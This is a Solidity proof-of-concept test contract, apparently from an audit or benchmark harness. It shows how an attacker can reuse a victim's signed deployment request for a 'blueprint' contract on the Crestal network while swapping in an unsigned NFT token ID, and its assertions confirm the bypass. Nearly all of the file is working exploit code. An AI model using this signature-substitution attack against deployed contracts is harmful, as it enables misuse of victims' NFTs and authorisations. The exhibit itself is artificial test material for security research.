// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L08_r2 is ExhibitHarness {
    function _sign(bytes32 pid, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory sig, address victim)
    {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _setupNft(address victim) private {
        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        bytes32 pid = keccak256("substituted-tokenid-project");
        string memory proposal = "proposal";
        string memory serverURL = "https://app.crestal.network";

        (bytes memory sig, address victim) = _sign(pid, proposal, serverURL);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupNft(victim);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            sig,
            uint256(2)
        );

        vm.prank(attacker);
        bool ok = _bypass("substitutedTokenId", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2);
        assertTrue(blueprint.getLatestDeploymentRequestID(victim) != bytes32(0));
    }
}
